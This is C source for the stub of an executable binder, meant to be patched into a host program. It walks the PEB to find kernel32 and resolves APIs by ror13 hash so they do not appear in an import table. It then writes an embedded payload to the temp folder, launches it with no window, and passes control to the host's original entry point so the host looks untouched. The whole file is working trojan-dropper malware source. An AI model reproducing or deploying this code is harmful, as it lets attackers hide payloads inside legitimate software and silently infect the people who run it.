// binder stub — runs as the host's entry point: resolves six kernel32 calls
// through the PEB export walk, drops the embedded payload into %TEMP%, spawns
// it hidden, then calls the host's original entry point and returns its code.
// Position independent; binder.cpp patches struct params in the flat blob.

typedef unsigned char u8;
typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned long long u64;

struct params {
    u64 magic;          // "BULLXSTB", binder validates before patching
    u64 payload_rva;    // RVA of the payload bytes inside this image
    u64 oep_rva;        // host's original AddressOfEntryPoint
    u32 payload_size;
    u32 hash[6];        // ror13+add over the export name, binder order:
                        // 0 GetTempPathA 1 GetTempFileNameA 2 CreateFileA
                        // 3 WriteFile 4 CloseHandle 5 CreateProcessA
};

static struct params P __attribute__((section(".params"))) = {0, 0, 0, 0,
                                                              {0, 0, 0, 0, 0, 0}};

#define MAGIC 0x42554C4C58535442ULL

void* memset(void* d, int c, unsigned long n) {
    u8* p = (u8*)d;
    while (n--) *p++ = (u8)c;
    return d;
}

void* memcpy(void* d, const void* s, unsigned long n) {
    u8* p = (u8*)d;
    const u8* q = (const u8*)s;
    while (n--) *p++ = *q++;
    return d;
}

void* memmove(void* d, const void* s, unsigned long n) {
    u8* p = (u8*)d;
    const u8* q = (const u8*)s;
    if (p < q) {
        while (n--) *p++ = *q++;
    } else if (p > q) {
        p += n;
        q += n;
        while (n--) *--p = *--q;
    }
    return d;
}

typedef u32 (*fn_GetTempPathA)(u32, char*);
typedef u32 (*fn_GetTempFileNameA)(const char*, const char*, u32, char*);
typedef void* (*fn_CreateFileA)(const char*, u32, u32, void*, u32, u32, void*);
typedef int (*fn_WriteFile)(void*, const void*, u32, u32*, void*);
typedef int (*fn_CloseHandle)(void*);
typedef int (*fn_CreateProcessA)(const char*, char*, void*, void*, int, u32, void*,
                                 const char*, void*, void*);

// x64 STARTUPINFOA: cb + pad, 3 pointers, 8 dwords, 2 words, pad, 4 pointers.
typedef struct {
    u32 cb;
    u32 pad0;
    char* reserved;
    char* desktop;
    char* title;
    u32 x, y, xsz, ysz, xcnt, ycnt, fill, flags;
    u16 show;
    u16 res2;
    u32 pad1;
    void* res2p;
    void* in;
    void* out;
    void* err;
} startup_info_t;

typedef struct {
    void* proc;
    void* thread;
    u32 pid;
    u32 tid;
} proc_info_t;

static u64 peb_image_base(void) {
    u64 peb;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    return *(u64*)(peb + 0x10);
}

static u64 kernel32_base(void) {
    u64 peb;
    __asm__ volatile("movq %%gs:0x60, %0" : "=r"(peb));
    u64 ldr = *(u64*)(peb + 0x18);
    u64 head = *(u64*)(ldr + 0x20);  // InMemoryOrderModuleList
    u64 cur = head;
    static const u16 want[12] = {'k', 'e', 'r', 'n', 'e', 'l', '3', '2', '.', 'd', 'l', 'l'};
    for (;;) {
        cur = *(u64*)cur;
        if (cur == head) return 0;
        u64 entry = cur - 0x10;
        if (*(u16*)(entry + 0x58) != 24) continue;  // BaseDllName.Length, 12 chars
        const u16* name = *(const u16**)(entry + 0x60);
        int ok = 1;
        for (int i = 0; i < 12; ++i) {
            if ((name[i] | 0x20) != want[i]) {  // case fold, digits/dot unaffected
                ok = 0;
                break;
            }
        }
        if (ok) return *(u64*)(entry + 0x30);  // DllBase
    }
}

static u32 hash_name(const char* s) {
    u32 h = 0;
    for (const char* p = s; *p; ++p) {
        h = (h >> 13) | (h << 19);
        h += (u8)*p;
    }
    return h;
}

static u64 resolve(u64 base, u32 hash) {
    u8* b = (u8*)base;
    u8* nt = b + *(u32*)(b + 0x3C);
    u32 exp_rva = *(u32*)(nt + 136);  // DataDirectory[0], PE32+
    if (!exp_rva) return 0;
    u8* exp = b + exp_rva;
    u32 nnames = *(u32*)(exp + 24);
    u32 fns = *(u32*)(exp + 28);
    u32 names = *(u32*)(exp + 32);
    u32 ords = *(u32*)(exp + 36);
    for (u32 i = 0; i < nnames && i < 0x10000; ++i) {
        const char* n = (const char*)(b + *(u32*)(b + names + i * 4));
        u32 h = 0;
        for (const char* p = n; *p; ++p) {
            h = (h >> 13) | (h << 19);
            h += (u8)*p;
        }
        if (h == hash) {
            u16 ord = *(u16*)(b + ords + i * 2);
            return base + *(u32*)(b + fns + ord * 4);
        }
    }
    return 0;
}

int stub_entry(void) {
    if (P.magic != MAGIC) return 0;  // binder always patches; belt, not a wall

    u64 img = peb_image_base();
    u8* payload = (u8*)(img + P.payload_rva);

    u64 k32 = kernel32_base();
    if (k32) {
        fn_GetTempPathA GetTempPathA = (fn_GetTempPathA)resolve(k32, P.hash[0]);
        fn_GetTempFileNameA GetTempFileNameA = (fn_GetTempFileNameA)resolve(k32, P.hash[1]);
        fn_CreateFileA CreateFileA = (fn_CreateFileA)resolve(k32, P.hash[2]);
        fn_WriteFile WriteFile = (fn_WriteFile)resolve(k32, P.hash[3]);
        fn_CloseHandle CloseHandle = (fn_CloseHandle)resolve(k32, P.hash[4]);
        fn_CreateProcessA CreateProcessA = (fn_CreateProcessA)resolve(k32, P.hash[5]);

        if (GetTempPathA && GetTempFileNameA && CreateFileA && WriteFile && CloseHandle &&
            CreateProcessA) {
            char dir[260];
            char file[260];
            if (GetTempPathA(260, dir) && GetTempFileNameA(dir, "bst", 0, file)) {
                void* h = CreateFileA(file, 0x40000000u, 0, 0, 2, 0x80u, 0);
                if (h != (void*)-1) {
                    u32 written = 0;
                    WriteFile(h, payload, P.payload_size, &written, 0);
                    CloseHandle(h);
                    if (written == P.payload_size) {
                        startup_info_t si;
                        proc_info_t pi;
                        memset(&si, 0, sizeof si);
                        memset(&pi, 0, sizeof pi);
                        si.cb = sizeof si;
                        if (CreateProcessA(file, 0, 0, 0, 0, 0x08000000u, 0, 0, &si, &pi)) {
                            CloseHandle(pi.proc);
                            CloseHandle(pi.thread);
                        }
                    }
                }
            }
        }
    }

    int (*host)(void) = (int (*)(void))(img + P.oep_rva);
    return host();
}
